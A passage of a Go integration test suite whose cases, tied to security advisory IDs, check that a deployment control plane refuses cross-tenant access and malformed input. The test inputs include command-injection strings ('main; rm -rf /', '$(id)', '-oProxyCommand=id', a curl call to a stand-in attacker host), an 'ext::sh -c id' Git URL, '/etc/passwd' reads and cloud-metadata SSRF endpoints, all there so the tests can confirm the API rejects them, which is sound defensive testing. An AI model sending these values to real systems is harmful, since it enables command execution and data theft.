//go:build linux && integration

package e2e

import (
	"context"
	"encoding/hex"
	"encoding/json"
	"net"
	"net/http"
	"net/netip"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/codename-dev/codename/internal/cp/bootstrap"
	"github.com/codename-dev/codename/internal/domain/trust"
	"github.com/codename-dev/codename/internal/platform/work"
	"github.com/codename-dev/codename/internal/transport/egress"
)

// spareBackup is the own backup credential no destination is bound to, so a new destination is refused only for
// what the request changes.
func spareBackup(h *advisoryHarness) string { return h.own.Versions["backup-spare"] }

func destinationBody(h *advisoryHarness, prefix string) map[string]any {
	return destinationPlan(fresh("rc-destination"), "https://s3.example.test", prefix, spareBackup(h))
}

func ownSource(h *advisoryHarness, branch string) map[string]any {
	return sourcePlan(fresh("rc-source"), branch, h.own.Versions["source-key"], h.own.Versions["webhook"])
}

func registryBody(origin, credential string) map[string]any {
	body := map[string]any{"name": fresh("rc-registry"), "origin": origin, "repository": "rc/app", "baseGeneration": 0}
	if credential != "" {
		body["pullCredentialRef"] = credential
	}
	return body
}

func notificationBody(endpoint, credential string) map[string]any {
	return map[string]any{"name": fresh("rc-notify"), "endpoint": endpoint, "eventTypes": []string{"example.codename.operation.completed"},
		"credentialRef": credential, "baseGeneration": 0}
}

func ownerPlansDestination(prefix string) step {
	return ownerPlans("own backup destination", func(*advisoryHarness) string { return "/api/v1/backup-destinations/plan" },
		func(h *advisoryHarness) any { return destinationBody(h, prefix) })
}

func ownerPlansSource() step {
	return ownerPlans("own GitHub source", func(h *advisoryHarness) string { return orgPath(h.own) + "/sources/github/plan" },
		func(h *advisoryHarness) any { return ownSource(h, "main") })
}

func ownerPlansRegistry() step {
	return ownerPlans("own registry", func(h *advisoryHarness) string { return orgPath(h.own) + "/registries/plan" },
		func(h *advisoryHarness) any {
			return registryBody("https://registry.example.test", h.own.Versions["registry-pull"])
		})
}

func ownerPlansNotification() step {
	return ownerPlans("own notification channel", func(h *advisoryHarness) string { return orgPath(h.own) + "/notifications/plan" },
		func(h *advisoryHarness) any {
			return notificationBody("https://hooks.example.test/rc", h.own.Versions["notification"])
		})
}

// ownerValidatesApplication is the control of the document checks: the same application without the attack's change
// validates.
func ownerValidatesApplication(t *testing.T, h *advisoryHarness) {
	t.Helper()
	reply := h.as("owner").send(t, "validate an own application", http.MethodPost, envPath(h.own)+"/spec/validate",
		documents(h.application(fresh("rc-app"), nil)), nil)
	if valid, ok := validation(reply); !ok || !valid {
		t.Errorf("%s %s: HTTP %d %s, want 200 with valid true: %s", reply.method, redacted(reply.path), reply.status, reply.code, truncated(reply.body))
	}
}

// validation reads the verdict of an answered spec/validate request.
func validation(reply apiReply) (valid, answered bool) {
	var result struct {
		Valid  *bool `json:"valid"`
		Errors []any `json:"errors"`
	}
	if reply.status != http.StatusOK || json.Unmarshal(reply.body, &result) != nil || result.Valid == nil {
		return false, false
	}
	return *result.Valid, *result.Valid || len(result.Errors) > 0
}

// notValid requires a document validation to refuse the document: the schema refusal, or an answer that names why
// the document is not valid.
func notValid(t *testing.T, reply apiReply) {
	t.Helper()
	if reply.status == http.StatusUnprocessableEntity && reply.code == "E-REQ-006" {
		return
	}
	if valid, answered := validation(reply); answered && !valid {
		return
	}
	t.Errorf("%s %s: HTTP %d %s, want 422 E-REQ-006 or 200 with valid false and its errors: %s", reply.method, redacted(reply.path), reply.status,
		reply.code, truncated(reply.body))
}

// backupCases are the E2E-13 bindings: backup destinations, policies and backups of the control plane stay inside
// the caller's organization, take only typed coordinates and offer no restore or database import in v0.1.
func backupCases() []advisoryCase {
	return []advisoryCase{
		{"GHSA-2xjq-p4xx-5x2p", ownerReads("own backup", func(h *advisoryHarness) string { return "/api/v1/backups/" + h.own.Backup }),
			func(t *testing.T, h *advisoryHarness) {
				h.restoreAbsent(t)
				hidden(t, h.as("owner").plan(t, "verify a victim backup", "/api/v1/backups/"+h.victim.Backup+"/verify/plan", generation(1)))
				hidden(t, h.as("owner").get(t, "victim backup", "/api/v1/backups/"+h.victim.Backup))
			}},
		{"GHSA-56qv-89fq-3h2q", ownerPlansDestination("rc"), func(t *testing.T, h *advisoryHarness) {
			owner, own, victim := h.as("owner"), h.own, h.victim
			invalid(t, owner.plan(t, "destination with a victim credential", "/api/v1/backup-destinations/plan",
				destinationPlan(fresh("rc-destination"), "https://s3.example.test", "rc", victim.Versions["backup"])))
			invalid(t, owner.plan(t, "destination with a runtime credential", "/api/v1/backup-destinations/plan",
				destinationPlan(fresh("rc-destination"), "https://s3.example.test", "rc", own.Versions["runtime"])))
			hidden(t, owner.get(t, "victim backup destination", "/api/v1/backup-destinations/"+victim.Destination))
			page(t, owner.get(t, "list backup destinations", "/api/v1/backup-destinations"), own.Destination, victim.Destination)
		}},
		{"GHSA-5vjv-73wr-rf79", ownerReads("own backups", func(*advisoryHarness) string { return "/api/v1/backups" }),
			func(t *testing.T, h *advisoryHarness) { h.backupObjects(t) }},
		{"GHSA-f6x8-vfwh-8hjr", ownerReads("own backup destination", func(h *advisoryHarness) string {
			return "/api/v1/backup-destinations/" + h.own.Destination
		}), func(t *testing.T, h *advisoryHarness) {
			owner, own, victim := h.as("owner"), h.own, h.victim
			invalid(t, owner.send(t, "verify with tool arguments", http.MethodPost, "/api/v1/backup-destinations/"+own.Destination+"/verify",
				map[string]any{"args": []string{"--config", "/etc/passwd"}}, nil))
			hidden(t, owner.send(t, "verify a victim destination", http.MethodPost, "/api/v1/backup-destinations/"+victim.Destination+"/verify",
				map[string]any{}, nil))
			h.privateDestinations(t)
		}},
		{"GHSA-f7mp-9jfp-mjrr", ownerReads("own backup", func(h *advisoryHarness) string { return "/api/v1/backups/" + h.own.Backup }),
			func(t *testing.T, h *advisoryHarness) {
				h.restoreAbsent(t)
				hidden(t, h.as("owner").get(t, "stream a victim operation with logs", "/api/v1/operations/"+h.victim.App.Operation+"/stream?includeLogs=true"))
				hidden(t, h.as("ai").get(t, "AI streams an outside operation with logs", "/api/v1/operations/"+h.own.Outside.Operation+"/stream?includeLogs=true"))
			}},
		{"GHSA-w223-vw9m-4f9c", ownerReads("own volume claim", func(h *advisoryHarness) string { return envPath(h.own) + "/volume-claims/" + h.own.Volume }),
			func(t *testing.T, h *advisoryHarness) { h.volumeTargets(t) }},
		{"GHSA-2gq3-9q77-8hgv", ownerPlansDestination("rc/daily"), func(t *testing.T, h *advisoryHarness) { h.storagePrefixes(t) }},
		{"GHSA-2w53-7ppr-3xpp", ownerReads("own backup policy", func(h *advisoryHarness) string { return "/api/v1/backup-policies/" + h.own.Policy }),
			func(t *testing.T, h *advisoryHarness) { h.backupAuthority(t) }},
		{"GHSA-j329-jw7j-rxjm", ownerReads("own backup policy", func(h *advisoryHarness) string { return "/api/v1/backup-policies/" + h.own.Policy }),
			func(t *testing.T, h *advisoryHarness) {
				owner, own, victim := h.as("owner"), h.own, h.victim
				checkpoint := withSpec(policyPlan(fresh("rc-policy"), h.ready.Installation, own.Destination), map[string]any{
					"recoveryCheckpoint": map[string]any{"destinationRef": victim.Destination, "credentialRef": victim.Versions["backup"]}})
				refused(t, owner.plan(t, "policy checkpointing into a victim destination", "/api/v1/backup-policies/plan", checkpoint),
					http.StatusUnprocessableEntity, "E-BACKUP-002")
				hidden(t, owner.plan(t, "back up with a victim policy", "/api/v1/backups/plan", map[string]any{"policyRef": victim.Policy, "baseGeneration": 1}))
				hidden(t, owner.get(t, "victim backup policy", "/api/v1/backup-policies/"+victim.Policy))
			}},
		{"GHSA-qh9m-682j-9fqr", func(t *testing.T, h *advisoryHarness) {
			h.memo["key"] = idempotent()["Idempotency-Key"]
			allowed(t, h.as("owner").send(t, "own backup destination", http.MethodPost, "/api/v1/backup-destinations/plan",
				destinationBody(h, "rc"), map[string]string{"Idempotency-Key": h.memo["key"]}), http.StatusCreated)
		}, func(t *testing.T, h *advisoryHarness) {
			owner := h.as("owner")
			refused(t, owner.send(t, "replay the key with other coordinates", http.MethodPost, "/api/v1/backup-destinations/plan",
				destinationBody(h, "elsewhere"), map[string]string{"Idempotency-Key": h.memo["key"]}), http.StatusConflict, "E-PLAN-004")
			h.policySchedules(t)
		}},
		{"GHSA-q33h-22xm-4cgh", ownerReads("export the own environment", func(h *advisoryHarness) string { return envPath(h.own) + "/spec/export" }),
			func(t *testing.T, h *advisoryHarness) {
				h.restoreAbsent(t)
				app := h.application(fresh("rc-app"), func(spec map[string]any) { spec["import"] = map[string]any{"file": "dump.sql", "engine": "psql"} })
				invalid(t, h.as("owner").plan(t, "import carrying a database file", envPath(h.own)+"/imports/bundle/plan",
					map[string]any{"bundle": map[string]any{"documents": []any{app}, "requiredSecretKeys": []string{}}, "baseGenerations": map[string]any{}}))
			}},
		{"GHSA-vm5p-43qh-7pmq", ownerReads("own backup policy", func(h *advisoryHarness) string { return "/api/v1/backup-policies/" + h.own.Policy }),
			func(t *testing.T, h *advisoryHarness) {
				owner, own, victim := h.as("owner"), h.own, h.victim
				hidden(t, owner.plan(t, "policy writing to a victim destination", "/api/v1/backup-policies/plan",
					policyPlan(fresh("rc-policy"), h.ready.Installation, victim.Destination)))
				hidden(t, owner.plan(t, "policy writing to an unknown destination", "/api/v1/backup-policies/plan",
					policyPlan(fresh("rc-policy"), h.ready.Installation, newUUID(t))))
				invalid(t, owner.plan(t, "policy backing up an application database", "/api/v1/backup-policies/plan",
					policyPlan(fresh("rc-policy"), own.App.ID, own.Destination)))
			}},
	}
}

// privateEndpoints are storage endpoints that are not public HTTPS origins.
var privateEndpoints = []string{"https://169.254.169.254", "https://127.0.0.1:9000", "https://[::1]", "https://10.0.0.1",
	"https://user:secret@s3.example.test", "https://s3.example.test/?x-id=--config", "http://s3.example.test"}

// escapingPrefixes are object prefixes that leave a destination's own or are no storage coordinate, and untypedBuckets
// bucket names that are no storage coordinate.
var (
	escapingPrefixes = []string{"../victim", "/absolute", "rc/../../victim", "rc/./x", strings.Repeat("p", 129)}
	untypedBuckets   = []string{"rc;bucket", "../rc", "RC_BUCKET"}
)

// scheduleChanges move a backup policy off the daily schedule and the bounded retention.
var scheduleChanges = map[string]map[string]any{
	"cron schedule":       {"schedule": "* * * * *"},
	"no retention":        {"retentionDays": 0},
	"unbounded retention": {"retentionDays": 1000},
	"shell schedule":      {"schedule": "daily; curl https://example.test"},
}

// privateDestinations refuses storage endpoints that are not public HTTPS origins.
func (h *advisoryHarness) privateDestinations(t *testing.T) {
	t.Helper()
	owner := h.as("owner")
	for _, endpoint := range privateEndpoints {
		invalid(t, owner.plan(t, "destination at "+endpoint, "/api/v1/backup-destinations/plan",
			destinationPlan(fresh("rc-destination"), endpoint, "rc", spareBackup(h))))
	}
}

// storagePrefixes keeps object prefixes and buckets typed storage coordinates.
func (h *advisoryHarness) storagePrefixes(t *testing.T) {
	t.Helper()
	owner := h.as("owner")
	for _, prefix := range escapingPrefixes {
		invalid(t, owner.plan(t, "destination prefix "+truncated([]byte(prefix)), "/api/v1/backup-destinations/plan",
			destinationPlan(fresh("rc-destination"), "https://s3.example.test", prefix, spareBackup(h))))
	}
	for _, bucket := range untypedBuckets {
		body := destinationPlan(fresh("rc-destination"), "https://s3.example.test", "rc", spareBackup(h))
		body["bucket"] = bucket
		invalid(t, owner.plan(t, "destination bucket "+bucket, "/api/v1/backup-destinations/plan", body))
	}
}

// backupAuthority keeps backup configuration and runs with people who administer the organization.
func (h *advisoryHarness) backupAuthority(t *testing.T) {
	t.Helper()
	ai, reader, own := h.as("ai"), h.as("reader"), h.own
	hidden(t, ai.plan(t, "AI starts a backup", "/api/v1/backups/plan", map[string]any{"policyRef": own.Policy, "baseGeneration": 1}))
	hidden(t, ai.plan(t, "AI sets a backup policy", "/api/v1/backup-policies/plan", policyPlan(fresh("rc-policy"), h.ready.Installation, own.Destination)))
	hidden(t, ai.send(t, "AI verifies a backup destination", http.MethodPost, "/api/v1/backup-destinations/"+own.Destination+"/verify", map[string]any{}, nil))
	hidden(t, ai.plan(t, "AI verifies a backup", "/api/v1/backups/"+own.Backup+"/verify/plan", generation(1)))
	hidden(t, reader.plan(t, "reader starts a backup", "/api/v1/backups/plan", map[string]any{"policyRef": own.Policy, "baseGeneration": 1}))
}

// policySchedules takes only the daily schedule and bounded retention.
func (h *advisoryHarness) policySchedules(t *testing.T) {
	t.Helper()
	owner, own := h.as("owner"), h.own
	for name, change := range scheduleChanges {
		invalid(t, owner.plan(t, "policy with a "+name, "/api/v1/backup-policies/plan",
			withSpec(policyPlan(fresh("rc-policy"), h.ready.Installation, own.Destination), change)))
	}
}

// sourceCases are the E2E-03 bindings: Git sources take typed branches and SHAs, and the webhook receiver resolves
// deliveries by hook ID only. The receiver gives one peer a burst of 16 deliveries per API process (R4V-004); these
// cases send 10 that reach the limiter, one at a time.
func sourceCases() []advisoryCase {
	return []advisoryCase{
		{"GHSA-3frc-cfh9-ch2c", ownerPlansSource(), func(t *testing.T, h *advisoryHarness) { h.branchInputs(t) }},
		{"GHSA-cg8g-x23v-5fw8", func(t *testing.T, h *advisoryHarness) {
			allowed(t, h.as("owner").plan(t, "deploy an own revision", appPath(h.own, h.own.App)+"/releases/plan",
				deployRevision(h.own.App.Revision)), http.StatusCreated)
		}, func(t *testing.T, h *advisoryHarness) {
			owner, own := h.as("owner"), h.own
			deploy := appPath(own, own.App) + "/releases/plan"
			for _, sha := range []string{"HEAD", "main; id", "--upload-pack=id", strings.Repeat("g", 40)} {
				invalid(t, owner.plan(t, "deploy source SHA "+sha, deploy, map[string]any{"baseGeneration": 1, "git": map[string]any{"sourceSha": sha}}))
			}
		}},
		{"GHSA-qxcw-cx35-2hrw", ownerValidatesApplication, func(t *testing.T, h *advisoryHarness) { h.customGit(t) }},
		{"GHSA-7h26-hg47-p9hx", func(t *testing.T, h *advisoryHarness) {
			allowed(t, h.deliver(t, "ping the own hook", h.own.Hook, "ping", []byte(`{"zen":"rc"}`), nil), http.StatusAccepted)
		}, func(t *testing.T, h *advisoryHarness) {
			hidden(t, h.deliver(t, "deliver to an unknown hook", newUUID(t), "push", []byte(`{"ref":"refs/heads/main"}`), nil))
			malformed(t, h.deliver(t, "deliver with a malformed signature", h.own.Hook, "push", []byte(`{"ref":"refs/heads/main"}`),
				map[string]string{"X-Hub-Signature-256": "sha1=" + strings.Repeat("a", 40)}))
			refused(t, h.deliverSigned(t, "deliver signed with a key the attacker chose", h.own.Hook, "push",
				[]byte(`{"ref":"refs/heads/main"}`), attackerHookKey, nil), http.StatusForbidden, "E-AUTH-002")
			hidden(t, h.as("ai").plan(t, "AI connects a source", orgPath(h.own)+"/sources/github/plan", ownSource(h, "main")))
			hidden(t, h.as("ai").get(t, "AI reads a source", orgPath(h.own)+"/sources/"+h.own.Source))
		}},
		{"GHSA-9x85-7gxq-fcr3", func(t *testing.T, h *advisoryHarness) {
			allowed(t, h.deliver(t, "push to the own hook", h.own.Hook, "push", []byte(`{"ref":"refs/heads/main"}`), nil), http.StatusAccepted)
		}, func(t *testing.T, h *advisoryHarness) {
			push := []byte(`{"ref":"refs/heads/main"}`)
			hidden(t, h.deliver(t, "deliver by application name", "own-app", "push", push, nil))
			hidden(t, h.deliver(t, "deliver to an unknown hook", newUUID(t), "push", push, nil))
			malformed(t, h.deliver(t, "deliver an unsupported event", h.own.Hook, "pull_request", push, nil))
			refused(t, h.deliverSigned(t, "push signed with a key the attacker chose", h.own.Hook, "push", push, attackerHookKey, nil),
				http.StatusForbidden, "E-AUTH-002")
			refused(t, h.deliver(t, "deliver plain text", h.own.Hook, "push", push, map[string]string{"Content-Type": "text/plain"}),
				http.StatusUnsupportedMediaType, "E-REQ-004")
			// The receiver refuses by the declared length before reading, so the body is offered with 100-continue and
			// never sent; a body written into a connection the receiver already closed would race its answer.
			refused(t, h.deliver(t, "deliver an oversized body", h.own.Hook, "push", append([]byte(`{"pad":"`+strings.Repeat("a", 1<<20)), '"', '}'),
				map[string]string{"Expect": "100-continue"}), http.StatusRequestEntityTooLarge, "E-REQ-003")
		}},
	}
}

// branchInputs takes approved branches as validated Git ref data only.
func (h *advisoryHarness) branchInputs(t *testing.T) {
	t.Helper()
	owner := h.as("owner")
	for _, branch := range []string{"main; rm -rf /", "$(id)", "--upload-pack=touch /tmp/rc", "--upload-pack", "../../etc", "main\nid", "-c core.sshCommand=id"} {
		invalid(t, owner.plan(t, "approved branch "+strconv.Quote(branch), orgPath(h.own)+"/sources/github/plan", ownSource(h, branch)))
	}
}

// customGit takes Git sources as an HTTPS URL and a ref, never extra transport fields or another scheme.
func (h *advisoryHarness) customGit(t *testing.T) {
	t.Helper()
	owner, own := h.as("owner"), h.own
	validate := envPath(own) + "/spec/validate"
	for _, url := range []string{"ext::sh -c id", "file:///etc/passwd", "ssh://git@github.com/example/rc.git", "http://github.com/example/rc.git"} {
		invalid(t, owner.send(t, "validate a Git URL "+url, http.MethodPost, validate, documents(h.application(fresh("rc-app"), gitSource(url, "main"))), nil))
	}
	invalid(t, owner.plan(t, "deploy a Git URL", appPath(own, own.App)+"/releases/plan", map[string]any{"baseGeneration": 1,
		"git": map[string]any{"sourceSha": strings.Repeat("a", 40), "url": "https://attacker.example.test/rc.git"}}))
	invalid(t, owner.plan(t, "source with a clone URL", orgPath(own)+"/sources/github/plan",
		with(ownSource(h, "main"), map[string]any{"url": "https://attacker.example.test/rc.git"})))
}

// fleetCases are the E2E-02 bindings: servers enroll with keys they generate and the control plane keeps no SSH keys.
func fleetCases() []advisoryCase {
	server := func(h *advisoryHarness) string { return orgPath(h.own) + "/servers/" + h.own.App.Server }
	addServer := ownerPlans("register an own server", func(h *advisoryHarness) string { return orgPath(h.own) + "/servers/plan" },
		func(*advisoryHarness) any { return newServerPlan(fresh("rc-server")) })
	return []advisoryCase{
		{"GHSA-v2pj-9x4j-7hcj", ownerReads("own server", server), func(t *testing.T, h *advisoryHarness) { h.serverKeys(t) }},
		{"GHSA-w9cp-jqfw-4xj9", func(t *testing.T, h *advisoryHarness) {
			page(t, h.as("owner").get(t, "list own servers", orgPath(h.own)+"/servers"), h.own.App.Server, h.victim.App.Server)
		}, func(t *testing.T, h *advisoryHarness) {
			owner, own, victim := h.as("owner"), h.own, h.victim
			page(t, owner.get(t, "list own agents", orgPath(own)+"/agents"), own.App.Agent, victim.App.Agent)
			hidden(t, owner.get(t, "victim server", orgPath(victim)+"/servers/"+victim.App.Server))
			hidden(t, owner.get(t, "victim agent", orgPath(victim)+"/agents/"+victim.App.Agent))
			hidden(t, owner.get(t, "victim agent under the own organization", orgPath(own)+"/agents/"+victim.App.Agent))
		}},
		{"GHSA-3w2c-jfr2-9pg9", addServer, func(t *testing.T, h *advisoryHarness) { h.enrollmentKeys(t) }},
		{"GHSA-9wqm-fg79-4748", addServer, func(t *testing.T, h *advisoryHarness) {
			owner, own := h.as("owner"), h.own
			h.sshAbsent(t)
			for _, address := range []string{"10.0.0.1; curl https://attacker.example.test", "$(id)", "-oProxyCommand=id"} {
				invalid(t, owner.plan(t, "private address "+strconv.Quote(address), orgPath(own)+"/servers/plan",
					withSpec(newServerPlan(fresh("rc-server")), map[string]any{"network": map[string]any{"provider": "byo", "privateAddress": address}})))
			}
			invalid(t, owner.plan(t, "server role ssh", orgPath(own)+"/servers/plan",
				withSpec(newServerPlan(fresh("rc-server")), map[string]any{"roles": []string{"ssh"}})))
		}},
		{"GHSA-wg8x-cgq4-vjxj", ownerReads("own enrollments", func(h *advisoryHarness) string { return orgPath(h.own) + "/enrollments" }),
			func(t *testing.T, h *advisoryHarness) { h.onboardingKeys(t) }},
		{"CVE-2026-110631", func(t *testing.T, h *advisoryHarness) {
			allowed(t, h.as("owner").get(t, "own enrollment", orgPath(h.own)+"/enrollments/"+h.own.Enrollment), http.StatusOK)
			h.memo["proof"] = h.approvalProof(t)
		}, func(t *testing.T, h *advisoryHarness) { h.emptyTrust(t) }},
	}
}

func unpresentedKey() map[string]any {
	return map[string]any{"fingerprint": "sha256:" + strings.Repeat("2", 64), "baseGeneration": 1}
}

// approvalProof is a valid step-up proof for approving the own enrollment with a key no agent presented.
func (h *advisoryHarness) approvalProof(t *testing.T) string {
	t.Helper()
	enrollment, err := work.ParseID(h.own.Enrollment)
	require(t, err)
	org, err := work.ParseID(h.own.Org)
	require(t, err)
	fingerprint, err := hex.DecodeString(strings.Repeat("2", 64))
	require(t, err)
	return h.stepUpFor(t, "approveEnrollment", work.ID{}, enrollment,
		trust.EnrollmentApprovalDigest(enrollment, org, work.Digest(fingerprint), work.ID{}))
}

// emptyTrust approves no enrollment without the key the agent presented, with or without a valid step-up, and leaves
// the enrollment pending.
func (h *advisoryHarness) emptyTrust(t *testing.T) {
	t.Helper()
	owner, own := h.as("owner"), h.own
	enrollment := orgPath(own) + "/enrollments/" + own.Enrollment
	presented := map[string]any{"fingerprint": own.EnrollmentKey, "baseGeneration": 1}
	refused(t, owner.send(t, "approve the presented key with a forged step-up", http.MethodPost, enrollment+"/approve", presented,
		idempotentWith(forgedProof())), http.StatusForbidden, "E-AUTH-003")
	refused(t, owner.send(t, "approve a key the agent never presented with a valid step-up", http.MethodPost, enrollment+"/approve",
		unpresentedKey(), idempotentWith(h.memo["proof"])), http.StatusForbidden, "E-AGENT-001")
	invalid(t, owner.send(t, "approve an empty fingerprint", http.MethodPost, enrollment+"/approve",
		map[string]any{"fingerprint": "sha256:" + strings.Repeat("0", 64), "baseGeneration": 1}, idempotentWith(forgedProof())))
	var state struct {
		Fingerprint string `json:"fingerprint"`
		Phase       string `json:"phase"`
	}
	decode(t, owner.get(t, "own enrollment after the refused approvals", enrollment), http.StatusOK, "own enrollment", &state)
	if state.Phase != "Pending" || state.Fingerprint != own.EnrollmentKey {
		t.Errorf("own enrollment is %s with key %s after refused approvals, want Pending with the presented key %s", state.Phase,
			state.Fingerprint, own.EnrollmentKey)
	}
}

func idempotentWith(proof string) map[string]string {
	headers := idempotent()
	headers["Codename-Step-Up"] = proof
	return headers
}

// buildCases is the E2E-06 binding: source imports take a validated URL, ref and SHA as data.
func buildCases() []advisoryCase {
	return []advisoryCase{
		{"GHSA-5cg9-38qj-8mc3", ownerValidatesApplication, func(t *testing.T, h *advisoryHarness) {
			owner, own := h.as("owner"), h.own
			submit := appPath(own, own.App) + "/artifacts/plan"
			artifact := map[string]any{"digest": "sha256:" + strings.Repeat("3", 64), "registryRef": own.App.Registry, "baseGeneration": 1}
			invalid(t, owner.plan(t, "artifact with a command as its source SHA", submit, with(artifact, map[string]any{"sourceSha": "HEAD; id"})))
			invalid(t, owner.plan(t, "artifact with a Git URL", submit, with(artifact, map[string]any{"gitUrl": "https://attacker.example.test/rc.git"})))
			validate := envPath(own) + "/spec/validate"
			invalid(t, owner.send(t, "validate a transport-helper URL", http.MethodPost, validate,
				documents(h.application(fresh("rc-app"), gitSource("ext::sh -c id", "main"))), nil))
			notValid(t, owner.send(t, "validate a URL carrying an option", http.MethodPost, validate,
				documents(h.application(fresh("rc-app"), gitSource("https://github.com/example/rc.git --upload-pack=id", "main"))), nil))
		}},
	}
}

// onboardingCases are the E2E-01 bindings: local one-time onboarding, MFA replay and the API's refusal to start
// without its identity key.
func onboardingCases() []advisoryCase {
	return []advisoryCase{
		{"GHSA-w3gm-rc4p-9rhj", func(t *testing.T, h *advisoryHarness) {
			allowed(t, h.local(t, "onboarding status", http.MethodGet, "/api/v1/bootstrap/status", "", nil), http.StatusOK)
		}, func(t *testing.T, h *advisoryHarness) {
			h.closedOnboarding(t)
			refused(t, h.local(t, "complete onboarding again", http.MethodPost, "/api/v1/bootstrap/complete", h.ready.SetupToken,
				map[string]string{"challengeId": newUUID(t), "totp": "000000"}), http.StatusForbidden, "E-AUTH-002")
		}},
		{"GHSA-h52x-gwf8-4h58", ownerReads("own organization", func(h *advisoryHarness) string { return orgPath(h.own) }),
			func(t *testing.T, h *advisoryHarness) { h.closedOnboarding(t) }},
		{"GHSA-9w72-9qww-qj6g", func(t *testing.T, h *advisoryHarness) {
			allowed(t, h.as("owner").get(t, "own tokens", orgPath(h.own)+"/tokens"), http.StatusOK)
			var challenge struct {
				ChallengeID string `json:"challengeId"`
			}
			reply := h.as("owner").send(t, "step-up challenge", http.MethodPost, "/api/v1/auth/step-up/challenge",
				map[string]string{"operation": "createToken", "orgRef": h.own.Org, "requestDigest": "sha256:" + strings.Repeat("4", 64)}, nil)
			decode(t, reply, http.StatusOK, "step-up challenge", &challenge)
			h.memo["challenge"] = challenge.ChallengeID
		}, func(t *testing.T, h *advisoryHarness) {
			refused(t, h.as("owner").send(t, "replay the last accepted TOTP code", http.MethodPost, "/api/v1/auth/step-up/verify",
				map[string]string{"challengeId": h.memo["challenge"], "totp": h.totp.used}, nil), http.StatusForbidden, "E-AUTH-003")
			h.roleAbsent(t)
		}},
		{"CVE-2026-110631", func(t *testing.T, h *advisoryHarness) {
			h.secondAPI(t, false)
		}, func(t *testing.T, h *advisoryHarness) { h.secondAPI(t, true) }},
	}
}

// secondAPI starts another API role of the installation on its own listeners. With an empty identity key file it must
// exit before it listens; with the installation's key the same configuration starts, which shows the key is the cause.
func (h *advisoryHarness) secondAPI(t *testing.T, emptyKey bool) {
	t.Helper()
	dir := t.TempDir()
	// The API role takes its bootstrap socket only in a directory nobody else may enter.
	require(t, os.Chmod(dir, 0o700))
	reserved, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp4", "127.0.0.1:0")
	require(t, err)
	address := reserved.Addr().String()
	require(t, reserved.Close())
	hooks, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp4", "127.0.0.1:0")
	require(t, err)
	webhook := hooks.Addr().String()
	require(t, hooks.Close())
	env := map[string]string{"CODENAME_MANAGEMENT_ADDRESS": address, "CODENAME_BOOTSTRAP_SOCKET": filepath.Join(dir, "bootstrap.sock"),
		"CODENAME_WEBHOOK_ADDRESS": webhook, "CODENAME_GITHUB_INTAKE_SOCKET": filepath.Join(filepath.Dir(os.Getenv("CODENAME_GITHUB_INTAKE_SOCKET")), "second.sock")}
	if emptyKey {
		empty := filepath.Join(dir, "identity.key")
		require(t, os.WriteFile(empty, nil, 0o600))
		env["CODENAME_IDENTITY_KEY_FILE"] = empty
	}
	logs := &apiLogs{}
	if !emptyKey {
		stop := runAPIRole(t, env, logs)
		stop()
		h.note(t, "second API role with the installation identity key started and stopped")
		return
	}
	for name, value := range env {
		t.Setenv(name, value)
	}
	ctx, cancel := context.WithTimeout(t.Context(), time.Minute)
	defer cancel()
	code := bootstrap.Run(ctx, []string{"--role", "api"}, logs)
	if code == 0 || strings.Contains(string(logs.text()), `"phase":"started"`) {
		t.Errorf("API role with an empty identity key exited %d: %s", code, redacted(logs.text()))
	}
	endpoint, err := netip.ParseAddrPort(address)
	require(t, err)
	conn, err := egress.DialFixtureLoopback(t.Context(), endpoint)
	if err == nil {
		_ = conn.Close()
		t.Errorf("API role with an empty identity key left %s listening", address)
	}
	h.note(t, "second API role with an empty identity key file exited "+strconv.Itoa(code)+" before listening on "+address)
}

// note records an observation that is not an HTTP exchange.
func (h *advisoryHarness) note(t *testing.T, text string) {
	t.Helper()
	if h.record != nil {
		h.record.Observations = append(h.record.Observations, observation{Phase: "control", Principal: "process", Method: "EXEC", Request: text})
	}
	t.Logf("process: %s", text)
}

// delayedWorkCases are the CH-03 bindings: no scheduled or interactive execution channel exists, streams and logs are
// bound to the caller's scope, and delayed plans are authorized again when applied.
func delayedWorkCases() []advisoryCase {
	ownOperation := ownerReads("own operation", func(h *advisoryHarness) string { return "/api/v1/operations/" + h.own.App.Operation })
	ownApp := ownerReads("own application", func(h *advisoryHarness) string { return appPath(h.own, h.own.App) })
	aiPlans := func(t *testing.T, h *advisoryHarness) {
		t.Helper()
		reply := h.as("ai").plan(t, "AI plans a deployment", appPath(h.own, h.own.App)+"/releases/plan", deployRevision(h.own.App.Revision))
		allowed(t, reply, http.StatusCreated)
		h.memoPlan(reply)
	}
	return []advisoryCase{
		{"GHSA-vx6x-6559-x35r", ownApp, func(t *testing.T, h *advisoryHarness) {
			h.terminalAbsent(t)
			page(t, h.as("ai").get(t, "AI lists operations", "/api/v1/operations"), h.own.App.Operation, h.own.Outside.Operation, h.victim.App.Operation)
		}},
		{"GHSA-7wmr-57mg-h5q6", aiPlans, func(t *testing.T, h *advisoryHarness) {
			h.scheduleAbsent(t)
			hidden(t, h.as("reader").send(t, "reader applies the AI plan", http.MethodPost, "/api/v1/change-plans/"+h.memo["plan"]+"/apply",
				map[string]any{}, h.ifMatch()))
		}},
		{"GHSA-r73h-qr3p-hf7f", ownerReads("own releases", func(h *advisoryHarness) string { return appPath(h.own, h.own.App) + "/releases" }),
			func(t *testing.T, h *advisoryHarness) {
				owner, own, victim := h.as("owner"), h.own, h.victim
				hidden(t, owner.get(t, "stream a victim operation", "/api/v1/operations/"+victim.App.Operation+"/stream"))
				refused(t, owner.get(t, "stream an own operation from a forged cursor", "/api/v1/operations/"+own.App.Operation+"/stream?cursor="+rand32()),
					http.StatusBadRequest, "E-REQ-002")
				hidden(t, owner.get(t, "victim releases", appPath(victim, victim.App)+"/releases"))
				hidden(t, owner.get(t, "victim releases under the own organization", h.crossedApp()+"/releases"))
			}},
		{"GHSA-wmqj-wr9q-327p", ownerReads("own application logs", func(h *advisoryHarness) string { return appPath(h.own, h.own.App) + "/logs" }),
			func(t *testing.T, h *advisoryHarness) {
				owner, own, victim := h.as("owner"), h.own, h.victim
				hidden(t, owner.get(t, "victim application logs", appPath(victim, victim.App)+"/logs"))
				hidden(t, owner.get(t, "victim application logs under the own organization", h.crossedApp()+"/logs"))
				malformed(t, owner.get(t, "log service selector carrying a command", appPath(own, own.App)+"/logs?service=web%3Bdocker%20ps"))
				refused(t, owner.get(t, "logs from a forged cursor", appPath(own, own.App)+"/logs?cursor="+rand32()), http.StatusBadRequest, "E-REQ-002")
			}},
